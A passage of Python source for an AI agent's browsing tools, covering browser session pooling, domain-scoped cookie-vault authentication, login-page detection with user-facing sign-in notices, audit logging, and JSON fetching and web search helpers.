        except Exception:
            notice = ""
        if notice and isinstance(answer, str):
            return f"{notice}\n\n{answer}"
        return answer
    return wrapper


_session_create_locks: dict[str, asyncio.Lock] = {}


async def _get_or_create_session_async(
    agent_id: str, domains: list[str], headed: bool,
) -> "AuthBrowser":
    """Async wrapper around `_get_or_create_session` that pins the
    initial `start()` to the new session's executor, so every later
    `_run_in_session` call lands on the same thread.

    Uses a per-agent asyncio.Lock to prevent duplicate browser launches
    when the LLM emits parallel browse_page tool calls in one round.

    Reuse is scope-exact — see `_session_scope_matches`."""
    if agent_id not in _session_create_locks:
        _session_create_locks[agent_id] = asyncio.Lock()
    async with _session_create_locks[agent_id]:
        existing = _active_browser_sessions.get(agent_id)
        if existing is not None and existing._page is not None:
            try:
                if existing._page.is_closed():
                    log.info("Stale session for %s (page closed) — recreating", agent_id)
                    _active_browser_sessions.pop(agent_id, None)
                elif not _session_scope_matches(existing, domains):
                    log.info(
                        "Session for %s is scoped to %s, call asks for %s — "
                        "replacing it rather than serving the wrong scope",
                        agent_id, sorted(existing._etld1s), domains,
                    )
                    try:
                        await _run_in_session(existing, "close")
                    except Exception as exc:
                        log.warning(
                            "closing mis-scoped session for %s: %s", agent_id, exc
                        )
                    _active_browser_sessions.pop(agent_id, None)
                else:
                    return existing
            except Exception:
                log.info("Stale session for %s (check failed) — recreating", agent_id)
                _active_browser_sessions.pop(agent_id, None)
        session = AuthBrowser(agent_id=agent_id, domains=domains, headed=headed)
        await _run_in_session(session, "start")
        _active_browser_sessions[agent_id] = session
        return session


async def _navigate_with_recovery(
    session: "AuthBrowser", agent_id: str, url: str, domains: list[str],
) -> "AuthBrowser":
    """Navigate, absorbing a transient failure without losing the browser.

    Order matters. A navigation can fail for two unrelated reasons, and
    they call for opposite responses:

    * the browser is gone (crashed, closed underneath us) — the session
      is unusable and must be replaced;
    * the navigation itself lost — a timeout, an aborted load, or a
      `goto` superseded by another navigation still in flight. The
      browser is fine; retrying on the same page is enough.

    Recycling on *any* exception treated the second case as the first:
    it tore down a working browser, dropped the page state, and in a
    headed session made the window vanish and a new one appear.

    Returns the session that ended up serving the navigation — the same
    one on the retry path, a fresh one after a genuine recycle.
    """
    try:
        await _run_in_session(session, "navigate", url)
        return session
    except Exception as nav_err:
        if not _is_session_dead(nav_err):
            log.info(
                "navigate failed (agent=%s, url=%s): %s — retrying on the "
                "same page (browser is alive)",
                agent_id, url, nav_err,
            )
            await _run_in_session(session, "navigate", url)
            return session
        log.warning(
            "navigate failed (agent=%s, url=%s): %s — session is dead, "
            "recreating",
            agent_id, url, nav_err,
        )
    try:
        await _run_in_session(session, "close")
    except Exception:
        pass
    _active_browser_sessions.pop(agent_id, None)
    session = await _get_or_create_session_async(agent_id, domains, True)
    await _run_in_session(session, "navigate", url)
    return session


_fetch_create_locks: dict[str, asyncio.Lock] = {}


async def _get_or_create_fetch_session(agent_id: str) -> "AuthBrowser":
    """Return this agent's headless fetch browser, opening one if needed.

    No auth domains, so `_check_domain` is a no-op and no vault entry is
    read — this browser exists only to run JS for `browse_page`."""
    if agent_id not in _fetch_create_locks:
        _fetch_create_locks[agent_id] = asyncio.Lock()
    async with _fetch_create_locks[agent_id]:
        existing = _fetch_sessions.get(agent_id)
        if existing is not None and existing._page is not None:
            try:
                if not existing._page.is_closed():
                    return existing
            except Exception:
                pass
            _fetch_sessions.pop(agent_id, None)
        session = AuthBrowser(
            agent_id=agent_id, domains=[], headed=False, anonymous=True,
        )
        await _run_in_session(session, "start")
        _fetch_sessions[agent_id] = session
        return session


async def _fetch_js_text(url: str, agent_id: Optional[str]) -> Optional[str]:
    """Render `url` in a real browser and return it as markdown.

    Reuses the agent's fetch browser across calls. Before this, every
    JS-needing page cost a full Camoufox launch and teardown — measured
    at 7 processes and ~7-10 s per call, repeated for each page in a
    research run. Falls back to the one-shot browser when no agent is
    known or the pooled one fails, so the tool never gets worse than it
    was.
    """
    if agent_id:
        try:
            session = await _get_or_create_fetch_session(agent_id)
            html = await _run_in_session(session, "fetch_html", url)
            # trafilatura in a thread: this coroutine runs on the service loop.
            return await asyncio.to_thread(_html_to_markdown, html)
        except (CamoufoxBinaryMissing, NonHtmlContentError):
            # Re-raise binary-missing and non-HTML refusals directly.
            raise
        except Exception as exc:
            log.warning(
                "pooled fetch browser failed (agent=%s, url=%s): %s — "
                "falling back to one-shot",
                agent_id, url, exc,
            )
            if _is_session_dead(exc):
                _fetch_sessions.pop(agent_id, None)
    return await asyncio.to_thread(
        _browse_with_camoufox, url, agent_id or "<anonymous>",
    )


def _html_to_markdown(html: str) -> str:
    """Trafilatura HTML→markdown conversion. Extracted so AuthBrowser and
    the T9 popup-fallback path share one conversion pipeline."""
    non_html = _detect_non_html("", b"", html or "")
    if non_html:
        raise NonHtmlContentError("", non_html, "")
    import trafilatura

    try:
        return trafilatura.extract(
            html,
            output_format="markdown",
            include_formatting=True,
            include_links=True,
            include_tables=True,
            favor_recall=True,
        ) or ""
    except AssertionError as exc:
        log.warning("HTML parser rejected non-HTML or malformed payload: %s", exc)
        return ""


def _auth_browse_html(
    agent_id: str, domain: str, url: str, headed: bool = True
) -> str:
    """Sync helper returning RAW HTML."""
    with AuthBrowser(agent_id=agent_id, domain=domain, headed=headed) as ab:
        try:
            ab.goto(url)
        except Exception as exc:
            if _is_download_starting_error(exc):
                raise NonHtmlContentError(
                    url, _guess_file_type_from_url(url) or "binary", ""
                ) from exc
            raise
        ct = getattr(ab, "_last_response_content_type", "")
        non_html = _detect_non_html(ct)
        if non_html:
            raise NonHtmlContentError(url, non_html, ct)
        html = ab.get_page_html()
        non_html = _detect_non_html(ct, b"", html)
        if non_html:
            raise NonHtmlContentError(url, non_html, ct)
        return html


def _auth_browse(
    agent_id: str, domain: str, url: str, headed: bool = True
) -> str:
    """Wrapper around `_auth_browse_html` + `_html_to_markdown`. Kept so
    existing tests that patch `_auth_browse` directly continue to work."""
    return _html_to_markdown(_auth_browse_html(agent_id, domain, url, headed))


# THE RULE FOR THIS LIST: a marker may match text a person can see on the
# page, or an attribute a form must carry to function — never the URL of a
# script, a path segment or a JSON key. Every page of a site serves the same
# script URLs, so such a marker describes the site's infrastructure and
# answers the same on a login page and a signed-in one, which is no signal
# at all. `challenge-platform` matched Cloudflare's own script tag on every
# page of a site and came out for it; `checking your browser` is the
# Cloudflare marker that stays, being a sentence somebody reads.
#
# Do not widen the list to catch one more page. Where HTML runs to hundreds
# of kilobytes around a few hundred characters of text, any token in any
# list eventually appears on any page.
_LOGIN_PAGE_MARKERS = (
    'type="password"',
    "type='password'",
    'autocomplete="current-password"',
    "autocomplete='current-password'",
    'autocomplete="new-password"',
    "autocomplete='new-password'",
    'name="password"',
    "name='password'",
    'autocomplete="one-time-code"',
    "autocomplete='one-time-code'",
    "verification code",
    "checking your browser",
)


def _page_wants_a_login(html: str) -> bool:
    """Does this page show a sign-in, or an unfinished step of one?

    It decides one thing: whether the tool result tells the agent to say in
    the chat that a sign-in is needed. It gates no write — the vault write
    is unconditional, and what stands in front of it are facts about
    cookies, not readings of a page (see `_persist_session_cookies`).

    So both ways of being wrong cost a sentence and nothing else. A sign-in
    missed here costs a notice the person did not need, as they are looking
    at the window; a page wrongly called a sign-in costs the opposite, the
    agent telling a signed-in person to sign in and stopping there. That
    second cost does not correct itself — the next navigate runs the same
    markers over the same site's HTML and answers the same.

    Read alone it answers "no" for a blank page, a 404 and an error, none of
    which is a signed-in session, so nothing may be inferred from it
    returning False."""
    return any(marker in (html or "").lower() for marker in _LOGIN_PAGE_MARKERS)


def _no_session_message(domain: str, etld1: str, agent_id: str) -> str:
    """Why a background fetch cannot run, and what does work instead."""
    from dpc_client_core import web_auth

    stored = ", ".join(
        sorted(
            resolved
            for row in web_auth.list_domains(agent_id)
            if (resolved := web_auth.resolve_etld1(row["domain"])) is not None
        )
    ) or "none yet"
    return (
        f"⚠️ No stored session for '{domain}' (registrable domain '{etld1}'), "
        f"so a background fetch would only download a login page nobody can "
        f"see. Sites with cookies stored for this agent: {stored}.\n"
        f"Call browse_page(url=..., use_auth=\"{etld1}\", keep_open=true) "
        f"instead: that opens a window on screen, and if the site asks for a "
        f"sign-in you tell the person in the chat and wait while they do it. "
        f"What the window holds for '{etld1}' is saved as they go, so this "
        f"call works once the sign-in is finished."
    )


def _login_needed_notice(etld1: str) -> str:
    """What the agent must say in the chat, spelled out for it.

    There is no push channel from a tool into the conversation: a tool
    returns a string to the model and the model writes the chat message. So
    the string has to be unambiguous about who acts next.

    The save it promises is the window's own site and nothing wider: the
    write side stays scoped to the window's registrable domain (ADR-028,
    Amendment 2026-09-11 (third) §3), other sites the window visits are
    not stored, and what is stored is the browser tools' to use again —
    no promise is made here about any other tool, because none of them
    gets these cookies."""
    site = etld1 or "this site"
    return (
        f"\n\n---\nA LOGIN IS NEEDED — this page is asking for a sign-in, and "
        f"the browser window for {site} is open on screen right now.\n"
        f"Say so in the chat in your own words: that {site} wants a login, "
        f"that the window is open, and that they should sign in there and "
        f"reply here when they are done. Then STOP and wait for their reply "
        f"— do not retry this page, and do not call any other tool, until "
        f"they answer. Tell them to finish the sign-in through any code or "
        f"verification step before replying: what the window holds for "
        f"{site} is saved as they go — while the window is open, and for "
        f"{site} only — so a sign-in stopped half way stores half a sign-in "
        f"and {site} will ask again. The saved sign-in is used again by "
        f"your browser tools on {site}; other sites this window visits are "
        f"not saved.\n---"
    )


def _login_unsaveable_notice(url: str) -> str:
    """The counterpart for an address with no registrable domain: the page
    is still asking for a sign-in and the person is still looking at it,
    so they still have to be told — but no save may be promised, because
    the vault has no jar to key an IP literal or `localhost` to, and a
    promise the code cannot keep is how the window above came to be opened
    for sign-ins it could never store."""
    return (
        f"\n\n---\nA LOGIN IS NEEDED — this page is asking for a sign-in, and "
        f"the browser window for {url} is open on screen right now.\n"
        f"Say so in the chat in your own words: that the site wants a "
        f"login, and that they can sign in in the window if they want to. "
        f"Also say that a sign-in there will NOT be saved: the address "
        f"names no registrable domain, so there is no per-site jar to "
        f"store it in and you cannot use it again later. Then STOP and "
        f"wait for their reply — do not retry this page, and do not call "
        f"any other tool, until they answer.\n---"
    )


def _sign_in_not_saved_notice(site: str, reason: str) -> str:
    """What to say when a window's cookies did not reach the vault.

    Every reason that arrives here is about the snapshot or the write and
    none is a reading of the page: the window held nothing for this site,
    the snapshot held nothing sendable and the stored jar was kept instead,
    or the write itself failed. A refusal the person is not told about is
    indistinguishable from a silent overwrite."""
    site = site or "this site"
    return (
        f"\n\n---\nNOTHING WAS SAVED for {site} ({reason}).\n"
        f"The cookies in this window were not written, and whatever was "
        f"already stored for {site} is untouched — nothing was lost.\n"
        f"Say so in the chat in your own words: that nothing was saved and "
        f"nothing was lost, and that if they meant to sign in to {site} they "
        f"should do it in the window — all the way through any code or "
        f"verification step — and reply here when they are done. Then STOP "
        f"and wait for their reply.\n---"
    )


def _domain_of(url: str) -> str:
    """Host part of a URL, for the audit row. Never raises."""
    try:
        from urllib.parse import urlparse
        return urlparse(url).netloc or "?"
    except Exception:
        return "?"


async def browse_page(
    ctx: ToolContext,
    url: str,
    size: str = "m",
    use_auth: Optional[str] = None,
    keep_open: bool = False,
    verify: bool = False,
    save_to: Optional[str] = None,
) -> str:
    """
    Fetch a web page and extract content as structured markdown.

    Uses trafilatura for high-quality extraction that preserves headings,
    lists, tables, and links. Falls back to basic text extraction if
    trafilatura fails.

    Size presets control output length:
      s = 5K chars (quick summary)
      m = 10K chars (default)
      l = 25K chars (deep reading)
      f = full content (no truncation)

    Args:
        ctx: Tool context (agent_root used to derive agent_id when use_auth set)
        url: URL to fetch
        size: Size preset (s/m/l/f)
        save_to: write the whole markdown to this file and name it in the
            header. The body of the answer is unchanged; the file is what
            survives the tool-result cap, and read_file pages through it.
        use_auth: If set, fetch the page authenticated for this domain.
            Routes through restricted AuthBrowser with cookies from the
            agent's encrypted vault (ADR-028). The URL must be within
            the same eTLD+1 as use_auth (subdomains allowed). Returns a
            re-login prompt if cookies are missing or expired.

    Returns:
        Page content as markdown
    """
    if use_auth:
        room = _room_login_refusal(ctx, "browse_page")
        if room:
            return room
        # Contract: ctx.agent_root is ~/.dpc/agents/{agent_id}/ (see
        # dpc_agent.utils.get_agent_root). Last path component IS the
        # agent_id. If the agent storage layout changes, this derivation
        # must move to a helper there — track via grep on `agent_root.name`.
        agent_id = ctx.agent_root.name

        from dpc_client_core import web_auth as _web_auth_mod

        # `resolve_etld1` is the vault's own key and a real Public Suffix
        # List resolver, so every subdomain spelling of a site lands on the
        # one jar and no spelling reaches another site's. None means the
        # input names no registrable domain at all.
        _requested_etld1 = _web_auth_mod.resolve_etld1(use_auth)
        if _requested_etld1 is None:
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status="auth_denied:not_a_domain",
            )
            return (
                f"⚠️ '{use_auth}' is not a registrable domain — it is a public "
                f"suffix, an address, or a bare name. Cookies cannot be scoped "
                f"to it (a jar for 'com' would be one jar for every .com site), "
                f"so pass the site itself, e.g. 'example.com'."
            )
        # The only gate left on this path, and it is about capability, not
        # permission: a headless fetch with no stored session renders the
        # site's login page into a window nobody can see, and the agent then
        # reports a logged-out page as the answer. Refuse in words instead,
        # and name the way out — the visible window, where a person can act.
        # `keep_open=True` is exempt because that IS the visible window: it
        # opens with whatever the vault holds, up to and including nothing.
        if not keep_open and not _web_auth_mod.has_session(
            agent_id, _requested_etld1
        ):
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status="auth_denied:no_session",
            )
            return _no_session_message(use_auth, _requested_etld1, agent_id)

        try:
            if keep_open:
                session = await _get_or_create_session_async(
                    agent_id, [use_auth], True,
                )
                session = await _navigate_with_recovery(
                    session, agent_id, url, [use_auth],
                )
                _note_turn_of_binding(session, ctx, await _read_page_url(session))
                html = await _run_in_session(session, "get_page_html")
            else:
                # headed=False, so this browser stays gated: the route gate
                # and the site's CDN manifest decide what it may reach. A
                # visible window is where that is relaxed, and nobody is
                # looking at this one.
                html = await asyncio.to_thread(
                    _auth_browse_html, agent_id, use_auth, url, False
                )
        except NonHtmlContentError as e:
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status=f"non_html:{e.file_type}",
            )
            return _non_html_refusal(e.url or url, e.file_type, e.content_type)
        except AuthRequiredError as e:
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status="auth_required"
            )
            return f"⚠️ {e}"
        except AuthExpiredError as e:
            _web_auth_mod.audit_append(agent_id, use_auth, url, status="expired")
            return f"⚠️ {e}"
        except ValueError as e:
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status="domain_mismatch"
            )
            return f"⚠️ {e}"
        except CamoufoxBinaryMissing as e:
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status="camoufox_missing"
            )
            return await _camoufox_binary_refusal(ctx, e)
        except ImportError:
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status="camoufox_missing"
            )
            return (
                "⚠️ Camoufox browser is not installed. Run "
                "`uv sync --extra browser --inexact` in dpc-client/core to enable."
            )
        except (RuntimeError, OSError) as e:
            if _is_download_starting_error(e):
                ftype = _guess_file_type_from_url(url) or "binary"
                _web_auth_mod.audit_append(
                    agent_id, use_auth, url, status=f"non_html:{ftype}",
                )
                return _non_html_refusal(url, ftype, "")
            # Camoufox launch / browser-binary failure / page load timeout
            # — surface to the agent as a single warning rather than a raw
            # stack trace. Common cases: missing browser binary, network
            # timeout (goto's 30s default), page render hang.
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status="browser_error"
            )
            return f"⚠️ Camoufox browser failed: {e}"

        ct = getattr(session, "_last_response_content_type", "") if keep_open else ""
        non_html = _detect_non_html(ct, b"", html)
        if non_html:
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status=f"non_html:{non_html}",
            )
            return _non_html_refusal(url, non_html, ct)
        try:
            # trafilatura in a thread: this coroutine runs on the service loop.
            text = await asyncio.to_thread(_html_to_markdown, html)
        except NonHtmlContentError as e:
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status=f"non_html:{e.file_type}",
            )
            return _non_html_refusal(e.url or url, e.file_type, e.content_type)
        # Success path — record byte size for cost / quota tracking.
        _web_auth_mod.audit_append(
            agent_id, use_auth, url, status=200, bytes_size=len(text)
        )
        saved_to, save_warning = _save_page_markdown(ctx, save_to, text)
        answer = _rendered_page_answer(
            url, html, text, size,
            session=(
                f"{'visible' if keep_open else 'headless'} browser, "
                f"auth domain {use_auth}"
            ),
            saved_to=saved_to, save_warning=save_warning,
        )
        if keep_open and _page_wants_a_login(html):
            _web_auth_mod.audit_append(
                agent_id, use_auth, url, status="login_page_shown",
            )
            answer += _login_needed_notice(_requested_etld1)
        elif keep_open and (
            declined := getattr(session, "_last_writeback_decline", None)
        ):
            # The page asks for no sign-in and the snapshot still did not
            # reach the vault — it held nothing for this site, or nothing
            # sendable. Different reason, same next act by the person.
            answer += _sign_in_not_saved_notice(_requested_etld1, declined)
        return answer

    if keep_open:
        agent_id = ctx.agent_root.name if hasattr(ctx, 'agent_root') else "anonymous"
        # The scope a use_auth window would have gotten, taken from the URL
        # itself: the registrable domain of the address is this window's
        # jar, so a sign-in made in it is stored for that site — loaded at
        # open, written back on the probe, kept off every other site (the
        # write side stays scoped, ADR-028 Amendment 2026-09-11 (third) §3).
        # Nothing about the approval moves with it: the plain-fetch card
        # still asks only to open the page, and "logged in as the owner"
        # stays what `use_auth` alone says. An address with no registrable
        # domain — an IP literal, localhost — opens unscoped and saves
        # nothing: the vault has no jar to key it to, and the notice below
        # says that rather than promising a save that cannot happen.
        from dpc_client_core import web_auth as _web_auth_mod

        window_scope = _web_auth_mod.resolve_etld1(url)
        window_domains = [window_scope] if window_scope else []
        if window_scope:
            # A scoped window loads the owner's saved jar for the site, so it is a login as
            # the owner whatever use_auth says (Anti #127): the room decides (ADR-049
            # Decision 9).
            room = _room_login_refusal(ctx, "browse_page")
            if room:
                return room
        try:
            session = await _get_or_create_session_async(
                agent_id, window_domains, True,
            )
            session = await _navigate_with_recovery(
                session, agent_id, url, window_domains,
            )
            html = await _run_in_session(session, "get_page_html")
            if window_scope:
                # The window carries an identity for its scope now, so it
                # takes the same per-turn mark a use_auth window does; a
                # session with no mark reads as the owner's, which fails
                # closed for foreign turns either way.
                _note_turn_of_binding(
                    session, ctx, await _read_page_url(session),
                )
        except CamoufoxBinaryMissing as e:
            return await _camoufox_binary_refusal(ctx, e)
        except NonHtmlContentError as e:
            return _non_html_refusal(e.url or url, e.file_type, e.content_type)
        except Exception as e:
            if _is_download_starting_error(e):
                return _non_html_refusal(url, _guess_file_type_from_url(url) or "binary", "")
            return f"⚠️ Camoufox browser failed: {e}"
        ct = getattr(session, "_last_response_content_type", "")
        non_html = _detect_non_html(ct, b"", html)
        if non_html:
            return _non_html_refusal(url, non_html, ct)
        try:
            # trafilatura in a thread: this coroutine runs on the service loop.
            text = await asyncio.to_thread(_html_to_markdown, html)
        except NonHtmlContentError as e:
            return _non_html_refusal(e.url or url, e.file_type, e.content_type)
        saved_to, save_warning = _save_page_markdown(ctx, save_to, text)
        answer = _rendered_page_answer(
            url, html, text, size,
            session=(
                f"visible browser, save scope {window_scope}"
                if window_scope else
                "visible browser, no save scope (the address names no "
                "registrable domain)"
            ),
            saved_to=saved_to, save_warning=save_warning,
        )
        if _page_wants_a_login(html):
            if window_scope:
                _web_auth_mod.audit_append(
                    agent_id, window_scope, url, status="login_page_shown",
                )
                answer += _login_needed_notice(window_scope)
            else:
                answer += _login_unsaveable_notice(url)
        return answer

    result = await asyncio.to_thread(_browse_sync, url)

    if not result.get("success", False) and "error" in result:
        return f"⚠️ Failed to fetch page: {result['error']}"
    if result.get("non_html_type"):
        return _non_html_refusal(
            url, result["non_html_type"], result.get("content_type", "")
        )

    text = result.get("text", "")
    sig = result.get("signals", {})
    agent_id = getattr(getattr(ctx, "agent_root", None), "name", None)
    renderer = "static"
    rendered_chars: Optional[int] = None
    binary_notice = ""

    if result.get("needs_js") or verify:
        try:
            js_text = await _fetch_js_text(url, agent_id)
        except NonHtmlContentError as e:
            return _non_html_refusal(e.url or url, e.file_type, e.content_type)
        except CamoufoxBinaryMissing as e:
            # The static text is still an answer; say why it was not rendered.
            js_text = None
            binary_notice = "\n\n" + await _camoufox_binary_refusal(ctx, e)
        if js_text is not None:
            rendered_chars = len(js_text)
            if len(js_text) > len(text or ""):
                text = js_text
                renderer = "camoufox"
    max_chars = _SIZE_PRESETS.get(size, _SIZE_PRESETS["m"])
    total = len(text)
    shown = min(total, max_chars) if max_chars else total
    # Saved before the preset cuts, so the file holds the page and not the
    # window: a file that repeats what the answer already carries is no
    # continuation at all.
    saved_to, save_warning = _save_page_markdown(ctx, save_to, text)
    full_text = text
    if max_chars and total > max_chars:
        text = text[:max_chars]

    header = _completeness_header(
        url, sig, renderer, rendered_chars, shown, total, size,
        saved_to=saved_to, save_warning=save_warning,
    )
    # The anonymous path wrote no audit record at all, so the two questions
    # this header now answers had no history behind them: 3 929 audit rows on
    # 2026-08-23, every one of them from the authenticated path. One line per
    # fetch turns "is a cut transport rare?" from an opinion into a count.
    if agent_id:
        try:
            from dpc_client_core import web_auth as _wa
            _wa.log_browser_action(
                agent_id, _domain_of(url), "fetch_anonymous", url,
                result="ok",
                html_chars=sig.get("html_chars"),
                text_chars=total,
                document_closed=sig.get("document_closed"),
                script_tags=sig.get("script_tags"),
                app_shell=bool(sig.get("app_shell_markers")),
                js_capable=sig.get("js_capable"),
                needs_js=bool(result.get("needs_js")),
                renderer=renderer,
                rendered_chars=rendered_chars,
                preset=size,
                shown_chars=shown,
            )
        except Exception as e:  # auditing must never break a fetch
            log.warning("anonymous fetch audit failed (%s): %s", url, e)

    return _page_answer(header, full_text, text, saved_to) + binary_notice


FETCH_JSON_WINDOW = 10_000  # chars of pretty-printed JSON per call


def _json_shape(data: Any) -> str:
    """One line saying what the document is, from the already-parsed object.

    The window below is a slice of pretty-printed text, so an agent that
    sees only the first 10 000 characters cannot tell whether the part it
    is missing is one more field or ten thousand records. `json.loads` has
    already produced the whole object by this point — the shape is free,
    and it answers "what else is in here" without asking the network
    again, which the offset does not.
    """
    if isinstance(data, dict):
        keys = list(data.keys())
        shown = ", ".join(str(k) for k in keys[:12])
        more = f" +{len(keys) - 12} more" if len(keys) > 12 else ""
        return f"object with {len(keys)} top-level keys [{shown}{more}]"
    if isinstance(data, list):
        if not data:
            return "empty array"
        return f"array of {len(data)} items, first is {type(data[0]).__name__}"
    return f"scalar ({type(data).__name__})"


def fetch_json(ctx: ToolContext, url: str, offset: int = 0, limit: int | None = None) -> str:
    """
    Fetch JSON data from a URL, one window of characters at a time.

    The old form cut at 10 000 chars and appended a bare `... (truncated)`:
    no size, no way to continue, and the cut lands mid-structure so what
    came back was not parseable JSON either. The window below says how
    large the document is, which slice of it this is, and how to ask for
    the next one — and names the price, because there is no buffer here:
    a second window is a second request to the server.

    Args:
        ctx: Tool context (unused)
        url: URL to fetch
        offset: First character of the pretty-printed document to return
        limit: How many characters to return (default FETCH_JSON_WINDOW)

    Returns:
        A window of the JSON document, prefixed with its bounds
    """
    import json

    result = _fetch_url(url)

    if not result["success"]:
        return f"⚠️ Failed to fetch JSON: {result['error']}"

    try:
        data = json.loads(result["content"])
        formatted = json.dumps(data, indent=2, ensure_ascii=False)
    except json.JSONDecodeError as e:
        return f"⚠️ Invalid JSON: {e}"

    total = len(formatted)
    window = FETCH_JSON_WINDOW if limit is None else max(1, limit)
    start = max(0, offset)
    if start >= total and total:
        return (
            f"[json from {url}: {total} chars total, offset={start} is past the"
            f" end — the last window starts at offset={max(0, total - window)}]"
        )
    chunk = formatted[start:start + window]
    end = start + len(chunk)
    if start == 0 and end >= total:
        return f"JSON from {url}:\n\n{formatted}"
    return (
        f"[json from {url}: {_json_shape(data)}, {total} chars pretty-printed"
        f" | this window is chars {start}-{end} — A SLICE, not parseable JSON,"
        f" it is cut mid-structure"
        + (
            f" | next window: fetch_json(url, offset={end}) — this RE-FETCHES"
            f" the document from the network]"
            if end < total
            else " | this is the final window]"
        )
        + f"\n\n{chunk}"
    )



def check_url(ctx: ToolContext, url: str) -> str:
    """
    Check if a URL is accessible.

    Args:
        ctx: Tool context (unused)
        url: URL to check

    Returns:
        Status information
    """
    import time

    start = time.time()
    result = _fetch_url(url, timeout=10)
    elapsed = time.time() - start

    if result["success"]:
        content_length = len(result.get("content", ""))
        return f"✓ URL accessible: {url}\n" \
               f"  Status: {result.get('status_code', 'OK')}\n" \
               f"  Response time: {elapsed:.2f}s\n" \
               f"  Content size: {content_length} bytes"
    else:
        return f"✗ URL not accessible: {url}\n" \
               f"  Error: {result['error']}\n" \
               f"  Time: {elapsed:.2f}s"


def _search_ddgs_sync(query: str, max_results: int, backend: str) -> list:
    from ddgs import DDGS
    with DDGS() as ddgs:
        return list(ddgs.text(query, max_results=max_results, backend=backend))


async def search_web_ddgs(ctx: ToolContext, query: str, max_results: int = 5, backend: str = "auto") -> str:
    """
    Search the web using multiple engines via ddgs (no API key required).

    Supports 8+ backends: duckduckgo, bing, brave, google, yandex, mojeek, yahoo, wikipedia.
    Returns title + URL + snippet for each result, reducing need to browse each page.

    Args:
        ctx: Tool context (unused)
        query: Search query
        max_results: Maximum number of results (1-20)
        backend: Search backend ("auto", "duckduckgo", "bing", "brave", "google", "yandex", "mojeek", "yahoo", "wikipedia")

    Returns:
        Search results with snippets
    """
    max_results = max(1, min(max_results, 20))

    try:
        results = await asyncio.to_thread(_search_ddgs_sync, query, max_results, backend)
    except ImportError:
        return "⚠️ ddgs package not installed. Run: pip install ddgs"
    except Exception as e:
        return f"⚠️ Search failed: {e}"

    if not results:
        return f"No results found for: {query}"

    output_lines = [f"Search results for '{query}' ({len(results)} found, backend={backend}):\n"]
    for i, r in enumerate(results, 1):
        title = r.get("title", "")
        url = r.get("href", "")
        snippet = r.get("body", "")
        output_lines.append(f"  {i}. {title}\n     {url}\n     {snippet}")

    return "\n\n".join(output_lines)


def _cleanup_screenshots_lru(screenshots_dir: Path, max_keep: int = 50) -> None:
    """Drop oldest *.png files in `screenshots_dir` until at most
    `max_keep` remain. Per-agent quota enforced by the
    `browser_screenshot` handler so disk usage stays bounded."""
    if not screenshots_dir.is_dir():
        return
    pngs = sorted(
        screenshots_dir.glob("*.png"), key=lambda p: p.stat().st_mtime,
    )
    excess = len(pngs) - max_keep
    if excess <= 0:
        return
    for old in pngs[:excess]:
        try:
            old.unlink()
        except OSError:
            pass


def _load_agent_summarize_config(agent_id: str) -> tuple[Optional[str], int, Optional[str]]:
    """Return (provider_alias, threshold, compute_host) for agent snapshot
    summarization. `provider_alias=None` falls back to llm_manager's
    default_provider; `threshold` defaults to SNAPSHOT_SUMMARIZE_THRESHOLD
    when missing or invalid in agent config; `compute_host` is the peer
    the agent is pinned to, if any."""
    try:
        from dpc_client_core.dpc_agent.utils import load_agent_config
        config = load_agent_config(agent_id)
    except Exception:
        return None, SNAPSHOT_SUMMARIZE_THRESHOLD, None
    provider = config.get("snapshot_summarize_provider") or None
    threshold = config.get("snapshot_summarize_threshold")
    if not isinstance(threshold, int) or threshold <= 0:
        threshold = SNAPSHOT_SUMMARIZE_THRESHOLD
    return provider, threshold, config.get("compute_host") or None


async def _maybe_summarize_snapshot(
    snapshot_text: str, ctx: ToolContext, agent_id: str,
) -> str:
    """Apply Phase 2 LLM summarization or Phase 1 line truncation when
    `snapshot_text` exceeds the per-agent threshold; pass through
    otherwise. Reads provider + threshold from agent config and pulls
    llm_manager from `ctx.dpc_service`.

    No task is passed to the summarizer. The only candidate on the
    context is `current_task_type`, which is the literal "chat" for
    every agent turn; handing that over as the user's task made the
    auxiliary model answer "is there a chat widget on this page?" and
    drop the elements the agent had navigated there to use. Without a
    task it keeps interactive elements and their refs, which is what
    the caller needs."""
    if not snapshot_text:
        return snapshot_text
    provider, threshold, compute_host = _load_agent_summarize_config(agent_id)
    if len(snapshot_text) <= threshold:
        return snapshot_text
    llm_manager = None
    dpc_service = getattr(ctx, "dpc_service", None)
    if dpc_service is not None:
        from dpc_client_core.dpc_agent.llm_adapter import _llm_manager_for_agent
        # A pinned agent's peer alias is asked of that peer, by its main calls' route.
        llm_manager = _llm_manager_for_agent(
            getattr(dpc_service, "llm_manager", None), compute_host, agent_id)
    return await _llm_summarize_snapshot(
        snapshot_text, None, llm_manager,
        provider_alias=provider, max_chars=threshold, ctx=ctx,
    )


_NO_SESSION_MSG = (
    "⚠️ No active browser session. Call "
    "browse_page(url, use_auth=<domain>, keep_open=true) first."
)


def _get_session_or_error(agent_id: str) -> Optional["AuthBrowser"]:
    session = _active_browser_sessions.get(agent_id)
    if session is None or session._page is None:
        return None
    return session


def _turn_token(ctx: Any) -> Optional[str]:
    """A token naming this turn, kept on its context (a ToolContext is one per turn), or None
    when the context takes no attribute."""
    token = getattr(ctx, "_browser_turn_token", None)
    if token is None:
        token = uuid.uuid4().hex
        try:
            setattr(ctx, "_browser_turn_token", token)
        except Exception:
            return None
    return token


_DEFAULT_PORTS = {"http": 80, "https": 443, "ws": 80, "wss": 443}


def _origin_of(url: Any) -> Optional[str]:
    """scheme://host[:port] of a URL in one canonical form, or None when it has none (about:blank,
    a garbled string, nothing). Scheme and host are lowercase, a host with non-ASCII letters is its
    IDNA (punycode) form, an IPv6 host is bracketed, and the scheme's default port (80 for http and
    ws, 443 for https and wss) is dropped: `http://host` and `http://host:80` are one origin, so a
    page that spells its default port is no false drift (follow-up 19, Zcode #199 finding 3). Any
    other port stays, and an unreadable one (`:99999`, `:abc`) gives None, which fails closed."""
    try:
        parts = _urlparse(str(url or "").strip())
        scheme = (parts.scheme or "").lower()
        host = (parts.hostname or "").lower()
        if not scheme or not host:
            return None
        try:
            host = host.encode("idna").decode("ascii")
        except UnicodeError:
